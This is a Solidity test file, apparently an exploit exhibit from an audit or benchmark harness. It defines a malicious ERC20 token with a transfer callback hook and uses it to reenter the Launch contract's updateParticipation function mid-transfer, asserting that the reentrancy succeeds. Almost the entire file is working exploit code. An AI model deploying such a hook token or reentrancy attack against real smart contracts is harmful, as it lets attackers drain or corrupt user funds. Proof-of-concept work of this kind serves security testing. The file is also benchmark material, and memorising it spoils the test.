// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";
import "../Launch.Participate.t.sol";

contract HookToken_666_L08_r1 {
    string public name = "Hook";
    string public symbol = "HOOK";
    uint8 public decimals = 18;
    uint256 public totalSupply;
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;

    address public hookTarget;
    bytes public hookData;
    bool public hookEnabled;
    bool public reentrySucceeded;
    bool public reentryAttempted;

    function mint(address to, uint256 amount) external {
        balanceOf[to] += amount;
        totalSupply += amount;
    }

    function approve(address spender, uint256 amount) external returns (bool) {
        allowance[msg.sender][spender] = amount;
        return true;
    }

    function transfer(address to, uint256 amount) external returns (bool) {
        _transfer(msg.sender, to, amount);
        return true;
    }

    function transferFrom(address from, address to, uint256 amount) external returns (bool) {
        allowance[from][msg.sender] -= amount;
        _transfer(from, to, amount);
        return true;
    }

    function _transfer(address from, address to, uint256 amount) internal {
        balanceOf[from] -= amount;
        balanceOf[to] += amount;
        if (hookEnabled && hookTarget != address(0)) {
            hookEnabled = false;
            reentryAttempted = true;
            (bool ok,) = hookTarget.call(hookData);
            if (ok) reentrySucceeded = true;
        }
    }

    function setHook(address target, bytes calldata data) external {
        hookTarget = target;
        hookData = data;
        hookEnabled = true;
    }
}

contract Exploit_666_L08_r1 is ExhibitHarness {
    HookToken_666_L08_r1 hookToken;
    bytes32 constant GROUP_ID = keccak256("hookGroup");
    bytes32 constant PART_ID_1 = keccak256("part1");
    bytes32 constant PART_ID_2 = keccak256("part2");
    bytes32 constant PART_ID_3 = keccak256("part3");
    bytes32 constant USER_ID = keccak256("user1");

    function exploit() internal override {
        _impact("token_decimals", 18);

        hookToken = new HookToken_666_L08_r1();
        address attacker = address(hookToken);
        _attacker(attacker);
        _protocol(address(launch));
        _measureToken(address(hookToken));

        hookToken.mint(attacker, 2000e18);

        _createGroup();
        _participate(attacker);

        bytes memory reentryData = _buildReentryUpdate(attacker);
        hookToken.setHook(address(launch), reentryData);

        _update(attacker, PART_ID_1, PART_ID_2, 500e18);

        assertTrue(hookToken.reentryAttempted(), "hook not triggered");
        assertTrue(hookToken.reentrySucceeded(), "reentrancy did not succeed");
    }

    function _createGroup() private {
        CurrencyConfig memory cfg = CurrencyConfig({tokenPriceBps: 1e18, isEnabled: true});
        LaunchGroupSettings memory settings = LaunchGroupSettings({
            finalizesAtParticipation: false,
            startsAt: block.timestamp,
            endsAt: block.timestamp + 1 days,
            maxTokenAllocation: 10000e18,
            minTokenAmountPerUser: 500e18,
            maxTokenAmountPerUser: 3000e18,
            status: LaunchGroupStatus.ACTIVE
        });
        vm.startPrank(manager);
        launch.createLaunchGroup(GROUP_ID, address(hookToken), cfg, settings);
        vm.stopPrank();
    }

    function _participate(address attacker) private {
        ParticipationRequest memory req = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: GROUP_ID,
            launchParticipationId: PART_ID_1,
            userId: USER_ID,
            userAddress: attacker,
            tokenAmount: 1000e18,
            currency: address(hookToken),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));
        vm.startPrank(attacker);
        hookToken.approve(address(launch), 1000e18);
        launch.participate(req, sig);
        vm.stopPrank();
    }

    function _buildReentryUpdate(address attacker) private returns (bytes memory) {
        UpdateParticipationRequest memory req = UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: GROUP_ID,
            prevLaunchParticipationId: PART_ID_1,
            newLaunchParticipationId: PART_ID_3,
            userId: USER_ID,
            userAddress: attacker,
            tokenAmount: 500e18,
            currency: address(hookToken),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));
        return abi.encodeWithSelector(Launch.updateParticipation.selector, req, sig);
    }

    function _update(address attacker, bytes32 prevId, bytes32 newId, uint256 tokenAmount) private {
        UpdateParticipationRequest memory req = UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: GROUP_ID,
            prevLaunchParticipationId: prevId,
            newLaunchParticipationId: newId,
            userId: USER_ID,
            userAddress: attacker,
            tokenAmount: tokenAmount,
            currency: address(hookToken),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));
        vm.startPrank(attacker);
        launch.updateParticipation(req, sig);
        vm.stopPrank();
    }
}
